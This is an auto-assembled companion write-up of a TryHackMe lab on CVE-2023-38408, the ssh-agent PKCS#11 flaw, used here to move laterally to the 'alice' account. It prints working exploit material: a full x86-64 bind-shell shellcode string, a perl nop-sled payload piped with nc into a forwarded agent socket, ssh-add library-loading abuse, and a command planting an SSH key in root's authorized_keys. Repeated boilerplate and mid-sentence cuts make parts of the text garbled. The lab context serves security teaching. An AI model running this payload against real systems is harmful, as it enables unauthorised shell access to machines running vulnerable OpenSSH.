# CVE 2023 38408

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64F2ABECEF933606`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: CVE-2023-38408.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/CVE-2023-38408.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** CVE 2023 38408.md
**Difficulty:** 

## Description

Learn how to move laterally abusing libraries' side effects in Ubuntu (CVE-2023-38408).

## Concept

Learn how to move laterally abusing libraries' side effects in Ubuntu (CVE-2023-38408).

## Objective

Reproduce the documented solution for CVE 2023 38408 and recover the flag.

## Prerequisites

- Your objective will to escalate privileges and compromise the "alice" account. Using the AttackBox, and not your VM is highly suggested since you will allow any user with the alice SSH key to access your VM, and you may need to have all the software installed for the exploitation. To get started, you need to set up the environment where your AttackBox will act as the Attacker box. Please note that Install: apt install net-tools

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 2 Background Info
- Task 3 Setup the environment
- Task 3 Setup the environment (command 2)
- Task 3 Setup the environment (command 3)

## Tools

netcat, gdb, file

## Phases

### analysis: Task 2  Background Info

Initially, ssh-agent allowed loading any shared library without filtering, leading to security concerns. In response to CVE-2016-10009, an allow-list (/usr/lib*/,/usr/local/lib/ by default) was added to limit library loading. However, it is possible to abuse the side effects of the library's constructors (dlopen) and destructors (dlclose) to manipulate memory and control the program flow. Code execution can be achieved by making the stack executable, registering a signal handler for SIGSEGV and

Documented artifact:
(gdb) x/100xgb $rsp+10100
0x7ffc7a85994c: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a859954: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a85995c: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a859964: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a85996c: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a859974: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a85997c: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a859984: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a85998c: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a859994: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a85999c: 0x90 0x90 0x90 0x90 0x90 0x90 0x90 0x90
0x7ffc7a8599a4: 0x90 0x90 0x90 0x90 0x90 0x48 0x31 0xc0
0x7ffc7a8599ac: 0x48 0x31 0xff 0x48

**Expected:** alice@workstation:~$ ps -aux | grep pkcs11-helperalice
1522 0.0 0.2 7788 5520 ? S 09:22 0:00 /usr/lib/openssh/ssh-pkcs11-helper
alice@workstation:~$ sudo gdb -p 1522
[snip]
29 ../sysdeps/unix/sysv/linux/poll.c: No such file or directory. (gdb) info proc mappings process 1522 Mapped address spaces:
Start Addr End Addr Size Offset Perms objfile
[snip]
0x7ffc7a83b000 0x7ffc7a85c000 0x21000 0x0 rwxp
[stack]
0x7ffc7a9df000 0x7ffc7a9e3000 0x4000 0x0 r--p
[vvar]
0x7ffc7a9e3000 0x7ffc7a9e5000 0x2000 0x0 r-xp
[vdso]
0xffffffffff600000 0xffffffffff601000 0x1000 0x0 --xp 
[snip]
...
──(witty㉿kali)-[~/Downloads]
└─$ ssh redqueenrebel@{target_ip}

redqueenrebel@workstation:~$ id;ls;ifconfig
uid=1002(redqueenrebel) gid=1002(redqueenrebel) groups=1002(redqueenrebel)
snap
Command 'ifconfig' not found, but can be installed with:
apt install net-tools
Please ask your administrator.

redqueenrebel@workstation:/home$ ls
alice  redqueenrebel  workstation
redqueenrebel@workstation:/home$ 
redqueenrebel@workstation:/home$ cd alice
-bash: cd: alice: Permission denied
redqueenrebel@workstation:/home$ sudo -l
[sudo] password for redqueenrebel: 
Sorry, user redqueenrebel may not run sudo on workstation.

### analysis: Task 3  Setup the environment

Your objective will to escalate privileges and compromise the "alice" account. Using the AttackBox, and not your VM is highly suggested since you will allow any user with the alice SSH key to access your VM, and you may need to have all the software installed for the exploitation. To get started, you need to set up the environment where your AttackBox will act as the Attacker box. Please note that the following steps are not necessary in a real-world environment and are specific to this vulnerab

```bash
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCs4FT0kCeBfQ1co/PeApZn3NmZ68mUwEEbtP598IcBBDgpe+AauGtOVNxsptmZD26yjhTXp4RJgrreUgPJQ8ICDUvASD/2W8GOl5XpYddbrcHy+djyViQV/69VskB2Y9LCobbkYPBUjIKlObqgamM7HhcNO3Zu65AAtbu+31+N+swygYjTRB37cjQOLgI7FM9nmuhyb8uSMtttTJRD7ybXPfiHV8YxLENuJU0BGggc9i/hXKQKwhEvnliiqw/XdpK/JyT6t65DFvYYkT21bPHpBDMNzPauUgr2yagKMFNe8HFQfk/QibTcLMeV0JmCGeOcv8oJP/T4xJnnoetMvZGEPZ4hXH7E3n2wksLjuF2se61/c+SIh6Zm+gUYQESTAmmbRPeTj7RcZPRN22knpSyu76eZKBf/dmHYXQlIk1gKsouFdposOpxYRJ4Wt97uEPihW/wzzT+QPcLyYoGpbFXJmpqNaOBVJw1n0KqB98dL5Ixa32FKTCzaBPHkDmK/I2M= alice@workstation" >> /root/.ssh/authorized_keys
```

### analysis: Task 3  Setup the environment (command 2)

Your objective will to escalate privileges and compromise the "alice" account. Using the AttackBox, and not your VM is highly suggested since you will allow any user with the alice SSH key to access your VM, and you may need to have all the software installed for the exploitation. To get started, you need to set up the environment where your AttackBox will act as the Attacker box. Please note that the following steps are not necessary in a real-world environment and are specific to this vulnerab

Documented artifact:
redqueenrebel@workstation:~# echo "{target_ip}" > /tmp/ip.txt

### analysis: Task 3  Setup the environment (command 3)

Your objective will to escalate privileges and compromise the "alice" account. Using the AttackBox, and not your VM is highly suggested since you will allow any user with the alice SSH key to access your VM, and you may need to have all the software installed for the exploitation. To get started, you need to set up the environment where your AttackBox will act as the Attacker box. Please note that the following steps are not necessary in a real-world environment and are specific to this vulnerab

Documented artifact:
redqueenrebel@workstation:/tmp$ rm -rf /tmp/ssh*

┌──(root㉿kali)-[~/.ssh]
└─# echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCs4FT0kCeBfQ1co/PeApZn3NmZ68mUwEEbtP598IcBBDgpe+AauGtOVNxsptmZD26yjhTXp4RJgrreUgPJQ8ICDUvASD/2W8GOl5XpYddbrcHy+djyViQV/69VskB2Y9LCobbkYPBUjIKlObqgamM7HhcNO3Zu65AAtbu+31+N+swygYjTRB37cjQOLgI7FM9nmuhyb8uSMtttTJRD7ybXPfiHV8YxLENuJU0BGggc9i/hXKQKwhEvnliiqw/XdpK/JyT6t65DFvYYkT21bPHpBDMNzPauUgr2yagKMFNe8HFQfk/QibTcLMeV0JmCGeOcv8oJP/T4xJnnoetMvZGEPZ4hXH7E3n2wksLjuF2se61/c+SIh6Zm+gUYQESTAmmbRPeTj7RcZPRN22knpSyu76eZKBf/dmHYXQlIk1gKsouFdposOpxYRJ4Wt97uEPihW/wzzT+QPcLyYoGpbFXJmpqNaOBVJw1n0KqB98dL5Ixa32FKTCzaBPHkDmK/I2M= alice@workstation" >> /root/.ssh/authorized_keys
                                                                      
┌──(root㉿kali)-[~/.ssh]
└─# ls     
authorized_keys  known_hosts  known_hosts.old
                                                                      
┌──(root㉿kali)-[~/.ssh]
└─# cat authorized_keys 
ssh-rsa AAAAB3NzaC

### exploitation: Task 4  Exploitation

Start Machine In this task, we will delve into running the exploit and gaining a more practical understanding of its functionality. For this particular scenario, we will be working with two machines: the workstation (a vulnerable instance of Ubuntu 21.04) and another server which is under the attacker's control (Attackbox). To simulate the vulnerable instance, a connection between the workstation and the server has been employed in the previous task. There is a user alice who is connected from t

Documented artifact:
alice@workstation:~$ eval `ssh-agent -s`
Agent pid 1286
alice@workstation ~ [SIGINT]> ssh root@{target_ip} -A

### exploitation: Task 4  Exploitation (command 2)

Start Machine In this task, we will delve into running the exploit and gaining a more practical understanding of its functionality. For this particular scenario, we will be working with two machines: the workstation (a vulnerable instance of Ubuntu 21.04) and another server which is under the attacker's control (Attackbox). To simulate the vulnerable instance, a connection between the workstation and the server has been employed in the previous task. There is a user alice who is connected from t

Documented artifact:
root@attacker:~# echo /tmp/ssh-*/agent.*
/tmp/ssh-NqLP6il36s/agent.3452
root@attacker:~# export SSH_AUTH_SOCK=/tmp/ssh-NqLP6il36s/agent.3452
root@attacker:~# ssh-add -s /usr/lib/systemd/boot/efi/linuxx64.elf.stub
Enter passphrase for PKCS#11: 
Could not add card "/usr/lib/systemd/boot/efi/linuxx64.elf.stub": agent refused operation

### exploitation: Task 4  Exploitation (command 3)

Start Machine In this task, we will delve into running the exploit and gaining a more practical understanding of its functionality. For this particular scenario, we will be working with two machines: the workstation (a vulnerable instance of Ubuntu 21.04) and another server which is under the attacker's control (Attackbox). To simulate the vulnerable instance, a connection between the workstation and the server has been employed in the previous task. There is a user alice who is connected from t

Documented artifact:
root@attacker:~#SHELLCODE=$'\x48\x31\xc0\x48\x31\xff\x48\x31\xf6\x48\x31\xd2\x4d\x31\xc0\x6a\x02\x5f\x6a\x01\x5e\x6a\x06\x5a\x6a\x29\x58\x0f\x05\x49\x89\xc0\x4d\x31\xd2\x41\x52\x41\x52\xc6\x04\x24\x02\x66\xc7\x44\x24\x02\x7a\x69\x48\x89\xe6\x41\x50\x5f\x6a\x10\x5a\x6a\x31\x58\x0f\x05\x41\x50\x5f\x6a\x01\x5e\x6a\x32\x58\x0f\x05\x48\x89\xe6\x48\x31\xc9\xb1\x10\x51\x48\x89\xe2\x41\x50\x5f\x6a\x2b\x58\x0f\x05\x59\x4d\x31\xc9\x49\x89\xc1\x4c\x89\xcf\x48\x31\xf6\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75\xf6\x48\x31\xff\x57\x57\x5e\x5a\x48\xbf\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x48\xc1\xef\x08\x57\x54\x5f\x6a\x3b\x58\x0f\x05' root@attacker:~# (perl -e 'print "\0\0\x27\xbf\x14\0\0\0\x10/usr/lib/modules\0\0\x27\xa6" . "\x90" x 10000'; echo -n "$ SHELLCODE") | nc -U "$SSH_AUTH_SOCK"
^C

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `CVE-2023-38408.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/CVE-2023-38408.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
